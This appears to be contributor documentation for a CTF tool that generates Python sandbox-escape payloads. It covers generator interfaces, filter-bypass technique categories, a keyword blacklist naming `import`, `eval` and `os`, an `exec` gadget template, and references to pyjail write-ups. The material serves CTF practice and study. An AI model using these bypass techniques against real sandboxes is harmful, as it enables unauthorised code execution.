### Pattern-Level

| Field | Type | Purpose |
|-------|------|---------|
| `keywordBlacklist` | `string[]` | Block specific words like `import`, `eval`, `os` |
| `allowedChars` | `string` | Whitelist — only these characters are permitted (supports regex and literal set) |
| `bannedRegex` | `string` | Custom regex pattern to reject matching payloads |
| `maxLength` | `number` | Maximum payload length (0 = unlimited) |
| `custom` | `string` | Free-text constraint description (for reference) |

---

## Generator Interface

```ts
export interface PayloadGenerator {
  name: string;
  description: string;
  category: GeneratorCategory;
  generate: (code: string, limitations: LimitationState, options?: GeneratorOptions) => PayloadResult | null;
}

export const generators: PayloadGenerator[] = [
  encodingBase64,
  encodingHex,
  encodingUnicodeEscape,
  bypassNoSpaces,
  bypassNoQuotes,
  bypassNoBrackets,
  bypassNoDots,
  bypassNoLetters,
  bypassNoDigits,
  bypassKeywordBlacklist,
  compositeNoQuotesNoDots,
  // ...
];
```

### Generator Contract

1. **Input:** The raw `intendedCode` string, `LimitationState` object, and optional `GeneratorOptions` (target, executionContext).
2. **Quick rejection:** If the limitation is incompatible with this technique, return `null` immediately.
3. **Generation:** Produce the payload string.
4. **Length check:** If `maxLength > 0` and payload exceeds it, return `null`.
5. **Return:** `{ payload: string, technique: string, category: string }`.

The engine (not the generator) handles global filtering — keyword blacklist, allowed chars, banned regex, dedup, sorting.

---

## Adding a New Technique

1. Create a file in `src/payloads/` under the appropriate subdirectory:
   - `encoding/` — encoding-based obfuscation
   - `bypass/` — syntax/character bypass
   - `composite/` — combined techniques
   - `advanced/` — CTF-specific patterns

2. Export a `PayloadGenerator` object:

```ts
// src/payloads/bypass/myTechnique.ts
import type { LimitationState, PayloadResult } from '../../types';
import type { GeneratorOptions, PayloadGenerator } from '../types';

const generate = (code: string, limitations: LimitationState, _options?: GeneratorOptions): PayloadResult | null => {
  if (limitations.noSomething) return null;
  const payload = transform(code);
  if (limitations.maxLength > 0 && payload.length > limitations.maxLength) return null;
  return { payload, technique: 'My Technique', category: 'bypass' };
};

export const myTechnique: PayloadGenerator = {
  name: 'myTechnique',
  description: '...',
  category: 'bypass',
  generate,
};
```

3. Register it in the barrel index (`src/payloads/bypass/index.ts`).

4. Run verification:

```bash
bun run typecheck && bun run lint && bun run build
```

---

## Adding a Finder Gadget

1. Create entries in the appropriate category file under `src/payloads/finder/gadgets/`:

```ts
// src/payloads/finder/gadgets/execute.ts
{
  id: 'execute_my_gadget',
  description: 'My custom execution gadget',
  produces: 'execute',
  requires: { builtins: 'builtins' },
  template: "{builtins}['exec']({userCode})",
  priority: 0,
  minPython: '3.9',
}
```

2. The gadget is automatically registered via `registerAllGadgets()` — no import needed (barrel file auto-includes from the array).

3. Run verification:

```bash
bun run typecheck && bun run lint && bun run build
```

---

## References

### Similar Projects

- **[Typhon Breaker](https://github.com/LamentXU123/Typhon)** — 337 stars. Comprehensive pyjail solver with 3-stage pipeline (tag scope → try bypasses → build payload), 15+ bypass transformations, hundreds of gadgets, local execution verification, WebUI. Uses recursive combinatorial bypass application up to configurable depth. [CN-SEC writeup](https://cn-sec.com/archives/4496278.html), [Blog post](https://www.cnblogs.com/LAMENTXU/articles/19101758).
- **[PyJailBreaker](https://github.com/jailctf/pyjailbreaker)** — 142 stars. Dependency-graph-driven pyjail payload generator with AST-level converter system. Gadgets declare sub-gadget dependencies, traverser finds minimal chains satisfying all constraints. Features `@register_converter` for type-based restriction handling.
- **[Parselmouth](https://github.com/Macr0phag3/parselmouth)** — 99 stars. Automated AST-level bypass framework extending `ast._Unparser`. 6 bypass classes with 30+ `by_*` methods including unique techniques (running-frame builtins, doc-index strings, NFKC ligature substitution, expression solver arithmetic, dict keyword-name extraction). Features min-length/min-set optimization, cache system, remote oracle support.

### Other Tools

- **[AutoJail](https://github.com/martcl/autojail)** (6 stars) — Simple blacklist/whitelist string generator.
- **[PyJailBreak](https://github.com/SecHack365-Fans/PyJailBreak)** (8 stars) — Black-box automated vulnerability scanning tool for Python servers with TypeScript frontend.

### Technique Collections

- **[jiegec/ctf-writeups](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md)** — Comprehensive pyjail techniques document with 30+ CTF challenge solutions, Quick Reference Cheatsheet covering all major bypass categories. Also hosted at [jia.je](https://jia.je/ctf-writeups/misc/pyjail.html).
- **[jailctf/pyjail-collection](https://github.com/jailctf/pyjail-collection)** (64 stars) — Curated collection of 60+ CTF pyjail challenges with descriptions and solution notes.
- **[salvatore-abello/pyjail](https://github.com/salvatore-abello/pyjail)** (28 stars) — 30+ curated pyjail challenges with difficulty ratings.
- **[Shirajuki Pyjail Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/)** — Modern comprehensive cheatsheet covering audit hook bypass, stable payloads, every shell method, f-string/codec escapes, and CTF solutions.
- **[yaklang/hack-skills sandbox-escape-techniques](https://github.com/yaklang/hack-skills/blob/main/skills/sandbox-escape-techniques/SKILL.md)** (329 stars) — Sandbox escape decision tree and full methodology across Python, seccomp, chroot, Docker, and browser sandboxes.
- **[DummyKitty's pyjail blog](https://dummykitty.github.io/tags/pyjail/)** — Generator frame escape deep dive (CISCN 2024 mossfern), TFCCTF 2025 Πjail syscall bypass, and more.

### CTF Writeups

- **[SECCON 2024 Quals 1linepyjail](https://github.com/maple3142/My-CTF-Challenges/tree/master/ImaginaryCTF%202024/calc)** — `help()` → pdb module loading technique.
- **[SECCON 2025 Quals excepython](https://jia.je/ctf-writeups/2025-12-13-seccon-ctf-2025-quals/excepython.html)** — Exception persistence + `\x2e` format string dot bypass.
- **[jailCTF 2025 one](https://jia.je/ctf-writeups/misc/pyjail/jailctf-2025-one.html)** — Single-dot `__getattribute__` lambda wrapper.
- **[hxp 39C3 CTF sponsored](https://jia.je/ctf-writeups/misc/pyjail/hxp-39c3-ctf-sponsored.html)** — List comprehension state machine for `.,(+)` ≤ 1.
- **[bluehens pyjail escape](https://halb.it/posts/bluehens-pyjail/)** — Fullwidth Unicode bypass + symbol-only number construction.
- **[Pepsipu's Albatross](https://blog.pepsipu.com/posts/albatross-redpwnctf)** — Detailed subclass walk explanation.
- **[CryptoCat's Build Yourself In](https://cryptocat.me/blog/ctf/2021/htb-cyber-apocalypse/misc/build_yourself_in/)** — Basic subclass enumeration for flag recovery.
- **[idekCTF 2022 Pyjail](https://crazymanarmy.github.io/2023/01/18/idek-2022-CTF-Pyjail-Pyjail-Revenge-Writeup/)** — Blocklist bypass via function globals.
- **[delroth's NdH 2013 escape](https://blog.delroth.net/2013/03/escaping-a-python-sandbox-ndh-2013-quals-writeup/)** — Classic code object construction + context manager traceback escape.
- **[SuperStormer osujail](https://github.com/SuperStormer/writeups/tree/master/osugamingctf_2024/osujail)** — Code object `.replace()` to update `co_names`/`co_consts`/`co_code`.
- **[maple3142 Just a pyjail](https://github.com/maple3142/My-CTF-Challenges/blob/master/TSJ%20CTF%202022/Just%20a%20pyjail/README.md)** — Generator frame + marshal code deserialization + arbitrary memory read/write via `LOAD_CONST` OOB.

### Python Sandbox Escape Reference

- **[PicoCTF Python Eval 5](https://www.gilgalab.com/blog/2013/05/06/Write-up-PicoCTF-python-eval-5.html)** — Subclass indexing to find `linecache` in `catch_warnings.__init__.__globals__`.
- **[CTFtime TJCTF 2018 The Abyss](https://ctftime.org/writeup/10822)** — Code object construction to bypass `__` word filter.
